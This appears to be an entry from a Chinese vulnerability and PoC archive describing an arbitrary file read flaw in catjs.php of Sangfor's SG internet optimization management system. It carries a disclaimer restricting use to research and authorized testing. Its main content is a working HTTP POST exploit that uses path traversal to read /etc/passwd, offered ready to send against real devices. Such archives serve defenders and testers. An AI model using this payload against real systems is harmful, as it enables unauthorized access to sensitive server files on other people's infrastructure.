---
title: 深信服 SG上网优化管理系统 catjs.php 任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: 深信服
product: 深信服SG上网优化管理系统
published: '2023-08-16'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2023-4963.html
biupoc_url: https://poc.biu.life/ti/u8MC5lgw0herNVOsUpIXVieYnUrV5BGILyY-qpaHLRT4Lh0tKYipFzZRPpBElahVUQBaOzHsqeE8_c5oGwkwvzdiql4RSNR-1P5smyFbKg3qCBwpd-vQFHL3zky-kW-botI
references:
- https://www.ddpoc.com/DVB-2023-4963.html
---

# 深信服 SG上网优化管理系统 catjs.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/u8MC5lgw0herNVOsUpIXVieYnUrV5BGILyY-qpaHLRT4Lh0tKYipFzZRPpBElahVUQBaOzHsqeE8_c5oGwkwvzdiql4RSNR-1P5smyFbKg3qCBwpd-vQFHL3zky-kW-botI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：深信服SG上网优化管理系统
- **收录日期**：2023-08-16
- **PoC 状态**：Public

## 描述

深信服 SG上网优化管理系统 catjs.php 存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器上的敏感文件

## PoC

```http
POST /php/catjs.php HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:116.0) Gecko/20100101 Firefox/116.0

["../../../../../../etc/passwd"]
```

独立文件：[`pocs/2023/2023_深信服-sg上网优化管理系统-catjs-php-任意文件读取漏洞.http`](../../pocs/2023/2023_深信服-sg上网优化管理系统-catjs-php-任意文件读取漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2023-4963.html
